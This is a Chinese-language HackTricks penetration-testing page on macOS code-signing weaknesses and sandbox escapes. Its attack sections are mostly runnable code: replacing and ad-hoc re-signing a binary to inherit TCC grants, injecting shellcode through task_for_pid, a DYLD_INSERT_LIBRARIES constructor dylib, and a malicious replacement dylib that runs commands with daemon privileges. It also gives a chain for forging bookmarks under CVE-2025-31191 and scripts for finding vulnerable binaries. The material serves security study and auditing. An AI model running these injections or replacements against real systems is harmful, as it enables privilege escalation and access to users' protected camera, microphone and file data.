# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>macOS 代码签名弱点与沙盒逃逸

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>临时签名的二进制文件

### <span class="translation-source-anchor" id="basic-information"></span>基本信息

**临时签名**（`CS_ADHOC`）会创建**没有证书链**的代码签名。它仍会对已签名的代码进行哈希，因此验证时可以检测到篡改，但它不会提供可供其他组件验证的开发者身份。替换并重新签名可执行文件会生成不同的 CodeDirectory/CDHash。<sup>[[1]](#references)[[4]](#references)</sup>

在 Apple Silicon Mac 上，所有可执行文件至少都需要临时签名。因此，你会在许多开发工具、Homebrew 软件包和第三方实用工具中发现临时签名。

### <span class="translation-source-anchor" id="why-this-matters"></span>为何这很重要

- **没有可验证的签名者身份**——仅接受路径、临时签名状态或未固定标识符的检查，无法确定是谁生成了该二进制文件。
- 位于**特权位置**（FDA、守护进程、辅助程序）的第三方临时签名二进制文件是优先攻击目标，尤其是在其文件或父目录可写时。
- 基于 CDHash、指定要求或要求的 TCC 检查**确实会**注意到替换。基于路径的策略则未必如此；请检查实际要求并重新测试授权，而不要假定重新签名后授权仍然有效。

### <span class="translation-source-anchor" id="discovery"></span>发现

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>攻击：替换二进制文件

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>可调试进程（get-task-allow）

### <span class="translation-source-anchor" id="basic-information-1"></span>基本信息

**`com.apple.security.get-task-allow`** 权限（或 `CS_GET_TASK_ALLOW` 标志）允许经授权的调试器获取进程任务端口，即使强化运行时通常会阻止此操作。成功附加的调试器可以读取内存、修改寄存器、注入代码并控制执行。<sup>[[3]](#references)</sup>

此权限**仅用于开发版本**。但有些第三方二进制文件在正式版本中也包含此权限。

> [!CAUTION]
> 正式版二进制文件若带有 `get-task-allow`，就构成了强大的利用手段。`taskgated`、调用方身份、沙盒、调试器权限以及开发者工具授权，仍会影响特定客户端能否获取任务端口；请同时使用 `lldb`/`debugserver` 和预期使用的注入器进行测试。成功附加后，注入的代码将以目标进程的权限、TCC 授权和安全上下文运行。

### <span class="translation-source-anchor" id="discovery-1"></span>发现

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>攻击：任务端口注入

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>未启用库验证与 DYLD 环境变量

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>运行时库验证清除

私有权限 **`com.apple.private.security.clear-library-validation`** 不会在进程启动时禁用库验证。相反，它允许进程在运行时对自身调用 `csops(..., CS_OPS_CLEAR_LV, ...)`。随后，XNU 会清除 `CS_REQUIRE_LV | CS_FORCED_LV`，前提是调用方具有该权限并满足处理程序的其他检查条件。因此，进程只有在执行到清除库验证的代码路径后，才可能成为可行的库注入目标。<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>致命组合

当二进制同时具有以下两项时：**both**<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation`（加载任意 dylib）
- `com.apple.security.cs.allow-dyld-environment-variables`（接受 DYLD 环境变量）

这是高价值的代码注入组合，因为强化运行时允许同时使用不受信任的库和 DYLD 环境变量。启动上下文仍可能清除 DYLD 变量（例如，在受保护或特权执行路径中），因此应核实确切的调用方式，不要将这对权限视为无条件有效。

### <span class="translation-source-anchor" id="discovery-2"></span>发现

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>攻击：DYLD_INSERT_LIBRARIES 注入

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>沙盒临时例外

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>它们如何削弱沙盒

沙盒临时例外（`com.apple.security.temporary-exception.*`）会在 App 沙盒中打开缺口：<sup>[[2]](#references)</sup>

| 例外 | 允许的操作 |
|---|---|
| `temporary-exception.mach-lookup.global-name` | 连接到系统范围的 XPC/Mach 服务 |
| `temporary-exception.files.absolute-path.read-write` | 读取/写入应用容器外的文件 |
| `temporary-exception.iokit-user-client-class` | 打开 IOKit 用户客户端连接 |
| `temporary-exception.shared-preference.read-only` | 读取其他应用的偏好设置 |
| `temporary-exception.files.home-relative-path.read-write` | 访问相对于 `~` 的路径 |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach 查找例外 = 沙盒逃逸原语

最危险的例外是 **mach-lookup**——它允许沙盒应用与特权守护进程通信：

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>攻击：通过 Mach-Lookup 逃逸沙盒

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>代码签名检查并不等同于 XPC 客户端完整性

XPC 服务可以从其审计令牌中提取代码签名状态来验证连接，并接受 Apple **平台二进制文件**或带有 `CS_REQUIRE_LV`/`CS_FORCED_LV` 的客户端。这些检查描述的是可执行文件及选定的进程标志；它们并不能证明当前地址空间中只包含受信任的代码。针对 ImageCapture 服务的研究表明，可注入的 Apple 二进制文件（例如 `/bin/ls`）可以通过 `DYLD_INSERT_LIBRARIES` 加载攻击者的动态库，然后以平台客户端身份连接。后续增加的库验证标志检查也被绕过；之后 Apple 在 macOS 15 中修改了该服务，要求提供其私有授权权限。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>攻击性审计工作流

1. 逆向分析 `listener:shouldAcceptNewConnection:`（或等效的底层 XPC 处理程序），并找出仅依据 `isPlatformBinary`、`kSecCodeInfoFlags`、`CS_PLATFORM_BINARY`、`CS_REQUIRE_LV` 或 `CS_FORCED_LV` 作出判断的逻辑。
2. 枚举能够使用该协议通信的 Apple 签名客户端，然后检查强化运行时和权限。仅有平台签名并不能证明 DYLD 注入已被阻止。
3. 在**目标 macOS 构建版本**上测试候选对象。如果构造函数动态库成功加载，就从该构造函数发起服务连接，使审计令牌归属于获准的平台进程。
4. 重新测试每个供应商补丁：在同一个授权判断中再加入一个可变的进程状态标志，可能无法消除这种“混淆代理”原语。

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> DYLD 行为、AMFI 策略和服务端检查会随 macOS 版本而变化。在完全修补过的主机上攻击失败，并不能证明同一攻击链在存在漏洞的版本上也会失败。

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>伪造安全范围书签（CVE-2025-31191）

安全范围书签会在多次启动之间保留用户选择的文件。沙盒扩展与启动会话绑定，因此 `ScopedBookmarkAgent` 会验证它并创建经 HMAC 验证、可长期使用的书签；应用之后提交该书签时，代理会对其进行验证并签发新的沙盒扩展。签名密钥存储在登录钥匙串中，并使用捆绑包标识符派生每个应用专属的密钥。<sup>[[7]](#references)</sup>

在受影响的系统上，钥匙串 ACL 可阻止不受信任的进程**读取** `com.apple.scopedbookmarksagent.xpc` 密钥，却无法阻止其删除该密钥。遭到入侵的沙盒应用可以用已知密钥和攻击者控制的 ACL 替换该条目，派生应用专属的 HMAC 密钥，伪造可写容器书签 plist 中的条目，并要求 `ScopedBookmarkAgent` 将其兑换为文件访问扩展。这使得任何使用安全范围书签的沙盒应用，都可能成为无需再次触发文件选择器交互即可实现任意文件访问的沙盒逃逸途径。Apple 已在 2025 年 3 月 31 日的安全更新中修复此问题。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>排查与攻击链

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

在存在漏洞的主机上的利用步骤如下：

1. 在使用持久性安全范围书签的沙盒应用中获得代码执行权限。
2. 将代理的钥匙串签名项替换为已知密钥，并设置宽松的 ACL。
3. 计算 `HMAC-SHA256(key=known_secret, data=bundle_id)`，并为应用可写书签存储中的一个有用路径伪造书签。
4. 触发应用程序正常的书签解析流程，使 `ScopedBookmarkAgent` 返回沙盒扩展。
5. 利用新获得的文件访问权限，覆盖该用户可访问的沙盒外可执行文件或数据目标。

这是一种**针对已修补版本的技术**：用它来理解信任边界并评估未修补的系统，而不要假定当前版本也存在此问题。进行当前测试时，应关注书签解析、身份绑定、钥匙串项生命周期，以及代理周边的混淆代理行为。

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Apple 私有权利

### <span class="translation-source-anchor" id="what-they-are"></span>它们是什么

以 `com.apple.private.*` 为前缀的 Entitlement 表示私有能力。**不要推断企业签名、MDM 或通过非 App Store 渠道分发就能授权使用这些 Entitlement。** 在 macOS 上，受限 Entitlement 需要在配置描述文件中获得授权；一些公开的 App Sandbox 和 Hardened Runtime Entitlement 不受限制。`codesign` 打印出的键值只是声明，并不能证明配置描述文件已授权该键值，也不能证明受保护操作会成功。<sup>[[8]](#references)</sup>

请参阅[危险 Entitlement 目录](macos-dangerous-entitlements.md)，了解特定能力的前置条件，以及调试器端与目标端 Entitlement 之间的区别。

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>危险的私有权利

| 权利 | 能力 |
|---|---|
| `com.apple.private.tcc.manager` | 完整读写 TCC 数据库 |
| `com.apple.private.tcc.allow` | 访问特定 TCC 服务 |
| `com.apple.private.security.no-sandbox` | 在沙盒外运行 |
| `com.apple.private.iokit` | 直接访问 IOKit 驱动程序 |
| `com.apple.private.kernel.\*` | 访问内核接口 |
| `com.apple.private.xpc.launchd.job-label` | 注册/管理 launchd 作业 |
| `com.apple.rootless.install` | 写入 SIP 保护的路径 |

### <span class="translation-source-anchor" id="discovery-3"></span>发现

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>自定义沙盒配置文件（SBPL）

### <span class="translation-source-anchor" id="what-they-are-1"></span>它们是什么

二进制文件可以附带以 SBPL（Seatbelt Profile Language，Seatbelt 配置文件语言）编写的**自定义沙盒配置文件**。这些配置文件可以比默认的 App Sandbox 限制更严格，也可以**宽松得多**。

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>审计自定义配置文件

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>可写的 Library 路径

### <span class="translation-source-anchor" id="what-they-are-2"></span>它们是什么

当二进制文件从当前用户**可写入**的路径加载动态库时，该库可能会被恶意代码替换。

### <span class="translation-source-anchor" id="discovery-4"></span>发现

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>攻击：动态库替换

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Apple 开发者 — 代码签名指南](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple 开发者 — App 沙盒](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple 开发者 — 权限](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h`（`CS_OPS_*` 操作和 `CLEAR_LV_ENTITLEMENT`）](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c`（`csops` / `CS_OPS_CLEAR_LV` 处理程序）](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [macOS 沙盒逃逸新时代：深入探索被忽视的攻击面，发现 10 多个新漏洞](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [分析 CVE-2025-31191：基于 macOS 安全范围书签的沙盒逃逸](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125：深入了解代码签名：配置描述文件](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
